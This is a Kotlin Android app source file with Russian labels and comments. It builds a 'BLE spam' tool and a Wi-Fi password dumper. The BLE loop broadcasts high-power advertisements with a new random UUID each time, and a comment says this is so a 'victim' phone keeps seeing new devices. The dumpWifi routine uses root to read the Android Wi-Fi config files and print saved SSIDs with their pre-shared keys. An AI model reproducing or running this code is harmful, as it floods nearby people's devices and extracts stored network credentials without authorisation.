package org.rocket.wifible

import android.Manifest
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothManager
import android.bluetooth.le.AdvertiseCallback
import android.bluetooth.le.AdvertiseData
import android.bluetooth.le.AdvertiseSettings
import android.bluetooth.le.BluetoothLeAdvertiser
import android.content.Context
import android.content.pm.PackageManager
import android.os.Bundle
import android.os.ParcelUuid
import android.util.Log
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import java.io.File
import java.util.Random
import java.util.UUID

class MainActivity : AppCompatActivity() {

    private val TAG = "ROCKET_BLE"
    private lateinit var output: TextView
    private lateinit var inputMessage: EditText
    
    private var advertiser: BluetoothLeAdvertiser? = null
    private var currentCallback: AdvertiseCallback? = null
    @Volatile private var spam = false
    private var spamThread: Thread? = null

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        val root = LinearLayout(this).apply { 
            orientation = LinearLayout.VERTICAL 
            setPadding(32, 32, 32, 32)
        }
        
        output = TextView(this).apply { setPadding(0, 32, 0, 32) }
        inputMessage = EditText(this).apply {
            hint = "Текст рекламы (до 20 символов)"
            setText("ROCKET")
        }

        val btnWifi = Button(this).apply {
            text = "Показать Wi-Fi пароли (root)"
            setOnClickListener { dumpWifi() }
        }
        val btnStart = Button(this).apply {
            text = "Старт BLE-спам"
            setOnClickListener { startBleSpam() }
        }
        val btnStop = Button(this).apply {
            text = "Стоп BLE-спам"
            setOnClickListener { stopBleSpam() }
        }
        
        listOf(inputMessage, btnWifi, btnStart, btnStop, output).forEach { root.addView(it) }
        setContentView(root)

        // Инициализация Bluetooth
        val bm = getSystemService(Context.BLUETOOTH_SERVICE) as BluetoothManager
        advertiser = bm.adapter?.takeIf { it.isEnabled }?.bluetoothLeAdvertiser

        // Запрос разрешений
        ActivityCompat.requestPermissions(this, arrayOf(
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.BLUETOOTH_ADVERTISE,
            Manifest.permission.BLUETOOTH_SCAN,
            Manifest.permission.BLUETOOTH_CONNECT
        ), 1)
    }

    // ---------- ЛОГИКА BLE-СПАМА ----------
    private fun startBleSpam() {
        if (advertiser == null) { 
            output.text = "Ошибка: BLE не поддерживается или выключен" 
            return 
        }
        if (spam) return // Уже запущен

        spam = true
        output.text = "BLE-спам запущен..."

        spamThread = Thread {
            val messageBytes = inputMessage.text.toString().toByteArray(Charsets.UTF_8)
            // Ограничиваем длину, чтобы не превысить лимит BLE (31 байт)
            val safeBytes = if (messageBytes.size > 20) messageBytes.copyOf(20) else messageBytes

            while (spam) {
                try {
                    val data = AdvertiseData.Builder()
                        // ВАЖНО: Уникальный UUID, чтобы телефон-жертва видел новое устройство
                        .addServiceUuid(ParcelUuid(UUID.randomUUID()))
                        .addManufacturerData(0xFFFF, safeBytes)
                        .build()

                    val settings = AdvertiseSettings.Builder()
                        .setAdvertiseMode(AdvertiseSettings.ADVERTISE_MODE_LOW_LATENCY)
                        .setTxPowerLevel(AdvertiseSettings.ADVERTISE_TX_POWER_HIGH)
                        .setConnectable(false)
                        .setTimeout(0)
                        .build()

                    // Создаем коллбэк и сохраняем ссылку на него
                    val callback = object : AdvertiseCallback() {
                        override fun onStartFailure(errorCode: Int) {
                            Log.e(TAG, "Ошибка рекламы: $errorCode")
                        }
                    }
                    currentCallback = callback
                    
                    if (advertiser != null) {
                        advertiser!!.startAdvertising(settings, data, callback)
                    }
                    
                    // ВАЖНО: Пауза с проверкой флага каждые 10 мс (для быстрой остановки)
                    var waited = 0
                    while (spam && waited < 100) {
                        Thread.sleep(10)
                        waited += 10
                    }
                    
                    // ВАЖНО: Останавливаем рекламу с ТЕМ ЖЕ коллбэком
                    if (advertiser != null) {
                        advertiser!!.stopAdvertising(callback)
                    }
                    
                } catch (e: Exception) {
                    Log.e(TAG, "Ошибка в потоке BLE", e)
                }
            }
        }.start()
    }

    private fun stopBleSpam() {
        spam = false // Даем сигнал потоку завершиться
        
        currentCallback?.let {
            try {
                if (advertiser != null) {
                    advertiser!!.stopAdvertising(it)
                }
            } catch (e: Exception) {
                Log.e(TAG, "Ошибка при остановке: $e")
            }
            currentCallback = null
        }
        
        output.text = "BLE-спам остановлен."
    }

    // ---------- WIFI ----------
    private fun dumpWifi() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            output.text = "Нужно разрешение на геолокацию"
            return
        }
        
        val paths = listOf(
            "/data/misc/apexdata/com.android.wifi/WifiConfigStore.xml",
            "/data/misc/wifi/WifiConfigStore.xml",
            "/data/misc/wifi/wpa_supplicant.conf"
        )
        val sb = StringBuilder()
        for (p in paths) {
            val f = File(p)
            if (f.exists() && f.canRead()) {
                sb.append("=== $p ===\n")
                val txt = f.readText()
                val ssidRegex = Regex("<string name=\"SSID\">\"?([^\"<]+)\"?</string>")
                val pskRegex = Regex("<string name=\"PreSharedKey\">\"?([^\"<]+)\"?</string>")
                val ssids = ssidRegex.findAll(txt).map { it.groupValues[1] }.toList()
                val psks = pskRegex.findAll(txt).map { it.groupValues[1] }.toList()
                for (i in ssids.indices) {
                    sb.append(ssids[i]).append(" -> ")
                       .append(psks.getOrNull(i) ?: "(нет/скрыт)").append("\n")
                }
            } else {
                sb.append("$p — нет доступа (нужен root)\n")
            }
        }
        output.text = sb.toString()
    }

    // ВАЖНО: Принудительная остановка при закрытии приложения
    override fun onDestroy() {
        super.onDestroy()
        spam = false
        currentCallback?.let { advertiser?.stopAdvertising(it) }
    }
}
